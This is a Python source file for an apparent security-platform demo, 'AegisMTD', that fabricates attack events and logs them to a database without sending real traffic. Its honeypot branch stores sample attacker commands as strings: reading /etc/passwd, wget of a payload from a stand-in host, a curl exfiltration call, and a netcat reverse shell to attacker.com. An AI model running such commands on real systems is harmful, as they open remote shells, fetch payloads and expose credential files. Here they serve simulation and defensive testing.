"""
AegisMTD - Attack Simulator
Simulates realistic cyber attacks for demonstration and testing
"""

import random
import time
import threading
from datetime import datetime

class AttackSimulator:
    """Simulates realistic cyber attacks for platform demonstration"""
    
    def __init__(self, db, geoip_service):
        self.db = db
        self.geoip = geoip_service
        self.running = False
        self.thread = None
        
        # Attack source IPs (simulated attackers)
        self.attacker_ips = [
            '45.142.212.61',    # Russia
            '185.220.101.32',   # Netherlands (Tor exit)
            '103.253.145.28',   # China
            '91.219.237.244',   # Ukraine
            '194.67.93.18',     # Romania
            '177.54.144.66',    # Brazil
            '202.134.4.210',    # Vietnam
            '41.77.136.250',    # Nigeria
            '195.154.146.35',   # France
            '23.129.64.218'     # USA
        ]
        
        # Attack types with probabilities
        self.attack_types = [
            ('directory_scan', 0.30),
            ('brute_force', 0.25),
            ('sql_injection', 0.15),
            ('xss_attack', 0.10),
            ('bot_scan', 0.10),
            ('config_exposure', 0.05),
            ('honeypot_hit', 0.05)
        ]
        
        # Attack targets
        self.targets = [
            '/admin', '/login', '/api', '/database', 
            '/config', '/backup', '/wp-admin', '/phpmyadmin',
            '/shell', '/console', '/.env', '/.git'
        ]
        
        # Severity levels
        self.severities = ['LOW', 'MEDIUM', 'HIGH', 'CRITICAL']
        
        # Simulation parameters
        self.min_interval = 5   # Minimum seconds between attacks
        self.max_interval = 15  # Maximum seconds between attacks
        self.burst_probability = 0.2  # 20% chance of burst attack
        self.burst_count = (3, 8)  # 3-8 attacks in a burst
    
    def start(self):
        """Start attack simulation"""
        if not self.running:
            self.running = True
            self.thread = threading.Thread(target=self._simulation_loop, daemon=True)
            self.thread.start()
            print("[AttackSimulator] Started")
    
    def stop(self):
        """Stop attack simulation"""
        self.running = False
        if self.thread:
            self.thread.join(timeout=5)
        print("[AttackSimulator] Stopped")
    
    def _simulation_loop(self):
        """Main simulation loop"""
        while self.running:
            try:
                # Decide if this is a burst attack
                if random.random() < self.burst_probability:
                    self._simulate_burst_attack()
                else:
                    self._simulate_single_attack()
                
                # Wait before next attack
                interval = random.uniform(self.min_interval, self.max_interval)
                time.sleep(interval)
                
            except Exception as e:
                print(f"[AttackSimulator] Error: {e}")
                time.sleep(5)
    
    def _simulate_single_attack(self):
        """Simulate a single attack"""
        # Select random attacker
        ip = random.choice(self.attacker_ips)
        
        # Select attack type based on probability
        attack_type = self._weighted_choice(self.attack_types)
        
        # Select target
        target = random.choice(self.targets)
        
        # Determine severity
        severity = self._determine_severity(attack_type)
        
        # Get geolocation
        geo = self.geoip.lookup(ip)
        
        # Log attack
        self.db.log_attack(
            ip=ip,
            attack_type=attack_type,
            severity=severity,
            target=target
        )
        
        # Special handling for honeypot hits
        if attack_type == 'honeypot_hit':
            commands = [
                'ls -la',
                'cat /etc/passwd',
                'wget http://malware.com/payload.sh',
                'curl http://attacker.com/exfil',
                'nc -e /bin/sh attacker.com 4444',
                'python -c "import os; os.system(\'whoami\')"'
            ]
            command = random.choice(commands)
            self.db.log_honeypot_interaction(ip, command, 'ssh')
        
        print(f"[AttackSimulator] {attack_type} from {ip} ({geo.get('country', 'Unknown')}) -> {target}")
    
    def _simulate_burst_attack(self):
        """Simulate burst of attacks from same source"""
        ip = random.choice(self.attacker_ips)
        count = random.randint(*self.burst_count)
        
        print(f"[AttackSimulator] BURST ATTACK: {count} attacks from {ip}")
        
        for _ in range(count):
            attack_type = self._weighted_choice(self.attack_types)
            target = random.choice(self.targets)
            severity = self._determine_severity(attack_type)
            
            self.db.log_attack(
                ip=ip,
                attack_type=attack_type,
                severity=severity,
                target=target
            )
            
            # Small delay between burst attacks
            time.sleep(random.uniform(0.1, 0.5))
        
        # Auto-block after burst
        self.db.log_blocked_ip(ip, 'burst_attack')
    
    def _weighted_choice(self, choices):
        """Select item based on probability weights"""
        items, weights = zip(*choices)
        total = sum(weights)
        r = random.uniform(0, total)
        upto = 0
        for item, weight in choices:
            if upto + weight >= r:
                return item
            upto += weight
        return items[-1]
    
    def _determine_severity(self, attack_type):
        """Determine severity based on attack type"""
        severity_map = {
            'sql_injection': 'CRITICAL',
            'xss_attack': 'HIGH',
            'brute_force': 'HIGH',
            'config_exposure': 'HIGH',
            'directory_scan': 'MEDIUM',
            'bot_scan': 'MEDIUM',
            'honeypot_hit': 'MEDIUM'
        }
        return severity_map.get(attack_type, 'LOW')
    
    def simulate_specific_attack(self, ip, attack_type, target):
        """Manually trigger specific attack (for testing)"""
        severity = self._determine_severity(attack_type)
        self.db.log_attack(ip, attack_type, severity, target)
        print(f"[AttackSimulator] Manual attack: {attack_type} from {ip}")
    
    def simulate_ddos(self, duration_seconds=30):
        """Simulate DDoS attack"""
        print(f"[AttackSimulator] DDoS simulation for {duration_seconds} seconds")
        start_time = time.time()
        
        while time.time() - start_time < duration_seconds:
            # Multiple attacks per second
            for _ in range(random.randint(5, 15)):
                ip = random.choice(self.attacker_ips)
                self.db.log_attack(ip, 'ddos', 'CRITICAL', '/api')
            time.sleep(1)
        
        print("[AttackSimulator] DDoS simulation complete")
    
    def get_stats(self):
        """Get simulator statistics"""
        return {
            'running': self.running,
            'attacker_count': len(self.attacker_ips),
            'attack_types': len(self.attack_types),
            'min_interval': self.min_interval,
            'max_interval': self.max_interval
        }
